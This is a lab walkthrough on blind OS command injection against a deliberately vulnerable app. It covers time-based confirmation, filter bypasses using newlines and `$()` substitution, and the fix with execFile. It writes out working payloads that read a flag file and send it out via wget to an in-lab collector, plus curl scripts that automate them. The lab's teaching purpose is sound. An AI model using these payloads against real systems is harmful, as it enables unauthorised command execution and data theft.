# Lab 17 — Blind OS Command Injection ("Pulsecheck") · Walkthrough

## 1. The idea (in plain words)
This is command injection (like Lab 16) with one twist: **you can't see the output.** Pulsecheck runs
`nslookup <host>` on the server, but the response just says "check completed" — it never shows you
what the command printed. So how do you know it worked, and how do you steal the flag you can't see?

You use **side channels** — ways to observe an effect *other than* reading the output:
- **Timing** — make the command take a measurable amount of time (`sleep 5`) and watch the response
  get slower. Proves the injection works ("blind confirmation").
- **Out-of-band (OOB) exfiltration** — make the server send the data *to you*, through a channel you
  can watch. Here, an injected `wget` sends the flag to an in-lab collector, and the **Beacon monitor**
  shows it.

## 2. Key technique
Inject a command that **calls back** with the secret: read `/tmp/flag.txt` and put it in a URL that
`wget` fetches from the collector — `GET /collect?d=<flag>`. The flag shows up in the monitor even
though the HTTP response told you nothing.

## 3. Setup
Sign in as **`demo` / `demo123`**. Type `127.0.0.1`, Schedule — you get a message + a response time,
but **no command output**. Read **`/robots.txt`**: it says the tool shells out blindly, the flag is in
`/tmp/flag.txt`, and beacons hit `GET /collect?d=…` on this origin (`127.0.0.1:3000` inside the box).

**First, confirm the injection with timing** (any tier where the chain isn't filtered):
```
host = 127.0.0.1; sleep 5
```
The response takes ~5 seconds — you're executing commands, blind.

The `host` field goes in a JSON body, so shell characters need no URL-encoding — type them raw.

## 4. LOW — chain with `;` and beacon out
No filter. Chain a `wget` that reads the flag and sends it to the collector.

**Browser way:** in *host* type, then Schedule:
```
127.0.0.1; wget -qO- http://127.0.0.1:3000/collect?d=$(cat /tmp/flag.txt)
```
Watch the **Beacon monitor** on the right — the flag appears.

**Terminal way:**
```bash
curl -s -c j -X POST localhost:3000/api/login -H 'content-type: application/json' \
  --data '{"username":"demo","password":"demo123"}'
curl -s -b j -X POST localhost:3000/api/monitor -H 'content-type: application/json' \
  --data '{"host":"127.0.0.1; wget -qO- http://127.0.0.1:3000/collect?d=$(cat /tmp/flag.txt)"}'
curl -s -b j localhost:3000/api/collected      # the beacon (with the flag) is here
```
**What happened:** the server ran `nslookup 127.0.0.1; wget …?d=$(cat /tmp/flag.txt)`. `$(cat …)`
substituted the flag into the URL; `wget` sent it to `/collect`; the monitor showed it. **Lesson:**
you don't need the output in the response — make the server deliver the secret to a channel you watch.

## 5. MEDIUM — `;` and `&` stripped, so chain with a newline
Medium removes `;` and `&`. A shell also treats a **newline** as a command separator (and the filter
forgot it):
```
127.0.0.1
wget -qO- http://127.0.0.1:3000/collect?d=$(cat /tmp/flag.txt)
```
(In the browser, press **Shift+Enter** for the line break. In JSON use `\n`.) **Lesson:** a denylist of
a few separators always misses one.

## 6. HIGH — separators stripped, so use command substitution
High strips `;`, `&`, `|`, and newlines — every *separator*. But you can still run a command with
**`$( … )`**: the shell executes what's inside and substitutes its output. You don't need the output —
you just need `wget` to *run* (its beacon is the side effect):
```
127.0.0.1$(wget -qO- http://127.0.0.1:3000/collect?d=$(cat /tmp/flag.txt))
```
**Terminal:**
```bash
curl -s -b j -X POST localhost:3000/api/monitor -H 'content-type: application/json' \
  --data '{"host":"127.0.0.1$(wget -qO- http://127.0.0.1:3000/collect?d=$(cat /tmp/flag.txt))"}'
curl -s -b j localhost:3000/api/collected
```
**What happened:** `$(wget …)` ran wget (beacon fired), and its output was glued into the hostname
`nslookup` received — harmless. **Lesson:** blocking separators isn't enough while a shell is in play;
substitution and backticks run commands too.

## 7. IMPOSSIBLE — don't use a shell at all
The secure build calls `execFile('nslookup', [host])`: the program and its arguments are passed
directly (an argv array), with **no shell**. `;`, `|`, newlines, `$()` are now just characters in the
hostname — `nslookup` fails to resolve the weird string, and nothing else runs. No timing delay, no
beacon. **Lesson:** the fix is the same as non-blind command injection — **remove the shell**
(`execFile`/`spawn` with an argv array), and validate a hostname against a strict allowlist. Blindness
changes how you *detect and exploit* it, not how you *fix* it.

## 8. Glossary
- **Blind injection** — the vulnerability gives no direct output; you infer results via side channels.
- **Time-based oracle** — using a controllable delay (`sleep`) as a yes/no signal.
- **Out-of-band (OOB) exfiltration** — sending stolen data to a channel you control (here, an HTTP
  beacon to a collector) instead of reading it in the response.
- **Command substitution** — `$( … )` / `` `…` ``: run a command and substitute its output; runs the
  command even though the output is thrown away.
- **`exec` vs `execFile`** — `exec` runs a string through `/bin/sh -c` (injectable); `execFile` runs a
  program with an argv array and no shell (safe).
